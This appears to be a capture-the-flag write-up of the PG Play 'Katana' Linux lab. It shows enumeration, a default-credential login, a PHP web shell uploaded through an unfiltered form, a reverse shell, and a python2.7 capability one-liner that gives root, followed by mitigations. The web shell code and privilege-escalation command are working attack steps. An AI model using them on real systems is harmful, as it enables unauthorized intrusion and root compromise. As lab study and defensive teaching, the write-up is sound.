# Katana (PG Play)

**OS:** Linux | **Date completed:** 01/12/2026

## Summary
Anonymous FTP and SMB led nowhere. A guessed default credential
(`admin:admin`) unlocked the Basic Auth page on port 8715, which was later
confirmed to be sitting in a directory exposed on port 80. Port 8088 hosted
a file upload form with no extension filtering, which allowed a PHP web
shell to be uploaded; the uploaded file was served from port 8715, giving
remote code execution and a reverse shell. Privilege escalation was
achieved through a misconfigured Linux capability on `python2.7`, giving a
shell as root.

## Enumeration

### Port scan
```bash
nmap -p- 192.168.154.83 --open -A -T5
```
```text
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 3.0.3
22/tcp   open  ssh         OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
80/tcp   open  http        Apache httpd 2.4.38 ((Debian))
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 4.9.5-Debian (workgroup: WORKGROUP)
7080/tcp open  ssl/http    LiteSpeed httpd
8088/tcp open  http        LiteSpeed httpd
8715/tcp open  http        nginx 1.14.2
| http-auth:
|_  Basic realm=Restricted Content
```
![Full nmap scan](images/01-nmap.png)

Seven services stood out: FTP (21), SMB (139/445), and four web ports
(80, 7080, 8088, 8715). Port 8715 required Basic auth credentials, so it
was parked until credentials turned up.

### FTP
Anonymous login was attempted and failed, so FTP was not a viable path.

```bash
ftp 192.168.154.83
```
![FTP anonymous login failed](images/07-ftp-anon-fail.png)

### SMB
Enumeration of available shares turned up nothing of use.

```bash
nxc smb 192.168.154.83 -u '' -p ''
nxc smb 192.168.154.83 -u '' -p '' --shares
```
![SMB enumeration](images/08-smb-enum.png)

### Web — port 80
The landing page on port 80 was reviewed manually.

![Port 80 landing page](images/02-port80-landing.png)

### Web — port 8715
Rather than fuzzing straight away, `admin:admin` was tried against the
Basic Auth prompt on port 8715 and worked.

![Port 8715 page](images/10-port8715-page.png)
![Port 8715 login with admin:admin](images/09-port8715-login-admin-admin.png)


Ports 7080 and 8088 showed the same "Katana X" content as port 80, and
port 8715, once authenticated, served the same page as well:

![Port 8715 showing same content](images/11-port8715-same-content.png)

### Web — port 80, directory fuzzing
Directory fuzzing was run against port 80 afterwards, which confirmed
where those credentials actually lived:

```bash
feroxbuster -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://192.168.154.83
```
![Port 80 fuzz results](images/06-port80-fuzz.png)

This revealed an exposed `/ebook/database` directory listing, containing
files with the `admin:admin` credentials already used above.

![Port 80 directory listing](images/03-port80-dir1.png)
![Index of /ebook/database](images/04-port80-dir2.png)
![Port 80 directory listing, continued](images/05-port80-dir3.png)

### Web — port 8088
Fuzzing this port, including common extensions, surfaced an upload page.

```bash
feroxbuster -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://192.168.154.83:8088 -x php html
```
![Port 8088 fuzz results](images/12-port8088-fuzz.png)
![Upload page (HTML form)](images/13-port8088-upload-page.png)
![Upload handler (PHP directory)](images/14-port8088-upload-dir.png)

## Initial Access

The upload form on port 8088 accepted `.php` files with no filtering. A
minimal PHP command-injection payload was written to confirm code
execution:

```bash
echo '<?php system($_GET['cmd']); ?>' > cmd.php
```

![Payload created with echo](images/15-cmdinj-payload.png)

The file was uploaded through the form on port 8088:

![Uploading cmd.php](images/16-cmdinj-upload.png)

After uploading, the application responded that the file had been "moved"
to another web server:

![File moved notice](images/17-file-moved-notice.png)

The uploaded file was reachable from port 8715 rather than 8088. Browsing
to it with the `cmd` parameter and running `id` confirmed command
execution:

```
http://192.168.154.83:8715/katana_cmd.php?cmd=id
```
![Command injection confirmed via port 8715](images/18-cmdinj-confirmed-8715.png)

With confirmed command execution, a PHP reverse shell (pentestmonkey) was
uploaded the same way and triggered by browsing to the shell on web to catch an interactive shell.

```bash
penelope -p 4445
```
![Reverse shell payload uploaded](images/19-revshell-upload.png)
![Reverse shell caught](images/20-revshell-caught.png)

## Privilege Escalation

`sudo -l` required a password that wasn't available, and SUID binary
enumeration turned up nothing exploitable.

```bash
sudo -l
```
![sudo -l prompts for password](images/21-sudo-l.png)

```bash
find / -perm -4000 2>/dev/null
```
![SUID check](images/22-suid-check.png)

Checking for Linux capabilities instead revealed `python2.7` with a
capability that allows privilege escalation:

```bash
getcap -r / 2>/dev/null
```
![Capabilities found](images/23-capabilities-found.png)


```bash
/usr/bin/python2.7 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

This spawned a root shell.

## Flag Locations
```bash
find / -name "local.txt" 2>/dev/null
find / -name "proof.txt" 2>/dev/null
```
![Flags located](images/24-flags.png)

## Lessons Learned
- Tried admin:admin manually before fuzzing — worth remembering to also
  confirm *where* a working credential actually lives, since the directory
  listing on port 80 would have revealed it without guessing
- Took a moment to realize the upload landed on a different port (8715)
  after the "moved" message, rather than staying on 8088
- Capability-based privesc isn't always the first thing checked; getcap
  should be a standard step alongside sudo -l and SUID checks


## Mitigations
- Remove default/weak credentials (`admin:admin`) from any exposed admin panel.
- Remove or restrict directory listings (e.g. `/ebook/database`) that
  expose credential files to unauthenticated users.
- Enforce file-type validation (not just extension checks) on upload
  functionality, and disable script execution in upload directories.
- Avoid serving uploaded content from a separate, less-monitored port/vhost
  without the same access controls as the upload endpoint.
- Audit `getcap -r /` as part of regular hardening; remove unnecessary
  capabilities like `cap_setuid` from interpreters such as `python2.7`.
- Replace Basic Auth over plaintext HTTP (port 8715 ran on `http`) with
  HTTPS and stronger authentication.